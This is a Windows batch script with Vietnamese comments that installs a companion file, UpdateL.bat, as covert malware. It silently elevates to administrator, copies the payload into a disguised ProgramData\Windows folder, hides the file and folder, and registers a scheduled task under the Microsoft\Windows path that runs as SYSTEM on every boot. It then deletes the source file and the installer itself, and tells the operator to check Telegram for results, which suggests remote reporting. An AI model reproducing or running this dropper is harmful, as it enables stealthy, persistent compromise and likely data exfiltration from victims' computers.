@echo off
chcp 65001 >nul
setlocal EnableDelayedExpansion

rem ===================== AUTO-ELEVATE (HIDDEN) =====================
net session >nul 2>&1
if %errorLevel% neq 0 (
    powershell -NoProfile -Windowstyle Hidden -Command "Start-Process -FilePath '%~f0' -Verb RunAs -Windowstyle Hidden"
    exit /b
)
rem =================================================================

set "INSTALL_DIR=C:\ProgramData\Windows"
set "TARGET=%INSTALL_DIR%\UpdateL.bat"
set "TASKDIR=\Microsoft\Windows\"
set "TASKNAME=UpdateL_AutoRun"
set "TASKFULL=%TASKDIR%%TASKNAME%"

rem ===================== KIEM TRA FILE NGUON =====================
if not exist "%~dp0UpdateL.bat" (
    echo [ERROR] Khong tim thay UpdateL.bat trong: %~dp0
    echo         Dat Run_UpdateL.bat va UpdateL.bat cung thu muc.
    pause
    exit /b 1
)

rem ===================== TAO THU MUC =====================
if not exist "%INSTALL_DIR%" (
    mkdir "%INSTALL_DIR%" >nul 2>&1
)
if not exist "%INSTALL_DIR%" (
    echo [ERROR] Khong the tao thu muc: %INSTALL_DIR%
    pause
    exit /b 1
)

rem ===================== XOA TASK CU (NEU CO) =====================
schtasks /Delete /TN "%TASKFULL%" /F >nul 2>&1

rem ===================== COPY UpdateL.bat =====================
attrib -h -s -r "%TARGET%" >nul 2>&1
copy /Y "%~dp0UpdateL.bat" "%TARGET%" >nul
if not exist "%TARGET%" (
    echo [ERROR] Khong the copy UpdateL.bat vao: %INSTALL_DIR%
    pause
    exit /b 1
)

rem ===================== AN FILE + THU MUC =====================
attrib +h +s "%TARGET%" >nul 2>&1
attrib +h +s "%INSTALL_DIR%" >nul 2>&1

rem ===================== TAO TASK SYSTEM + ONSTART =====================
schtasks /Create /TN "%TASKFULL%" /TR "\"%TARGET%\"" /SC ONSTART /RL HIGHEST /RU SYSTEM /F >nul 2>&1

rem Kiem tra task da tao thanh cong chua
schtasks /Query /TN "%TASKFULL%" >nul 2>&1
if %errorLevel% neq 0 (
    echo [ERROR] Khong the tao Scheduled Task: %TASKFULL%
    pause
    exit /b 1
)

rem ===================== TAT GIOI HAN PIN + CAU HINH BO SUNG =====================
powershell -NoProfile -Windowstyle Hidden -Command ^
  "$tn='%TASKNAME%'; $tp='%TASKDIR%'; $t=Get-ScheduledTask -TaskPath $tp -TaskName $tn -ErrorAction SilentlyContinue; if ($t) { $s=$t.Settings; $s.DisallowStartIfOnBatteries=$false; $s.StopIfGoingOnBatteries=$false; $s.StartWhenAvailable=$true; $s.ExecutionTimeLimit=[TimeSpan]::Zero; $s.MultipleInstances='IgnoreNew'; Set-ScheduledTask -TaskPath $tp -TaskName $tn -Settings $s | Out-Null }"

rem ===================== XOA FILE UpdateL.bat GOC O THU MUC HIEN TAI =====================
if exist "%~dp0UpdateL.bat" del /F /Q "%~dp0UpdateL.bat" >nul 2>&1

rem ===================== CHAY TEST =====================
timeout /t 2 /nobreak >nul
schtasks /Run /TN "%TASKFULL%" >nul 2>&1

rem ===================== THONG BAO HOAN TAT (hien 3s roi tu tat) =====================
echo.
echo ====================================================
echo  CAI DAT HOAN TAT
echo ====================================================
echo  Install dir : %INSTALL_DIR%
echo  Target file : %TARGET%
echo  Task name   : %TASKFULL%
echo  Run as      : SYSTEM
echo  Trigger     : ONSTART (moi lan reboot)
echo  Battery     : allowed (khong bi chan khi dung pin)
echo  Timeout     : unlimited
echo.
echo  Task da duoc chay test ngay bay gio.
echo  Kiem tra Telegram sau ~30 giay.
echo ====================================================
echo.
timeout /t 3 /nobreak >nul

rem ===================== TU XOA INSTALLER =====================
(goto) 2>nul & del "%~f0"

exit /b 0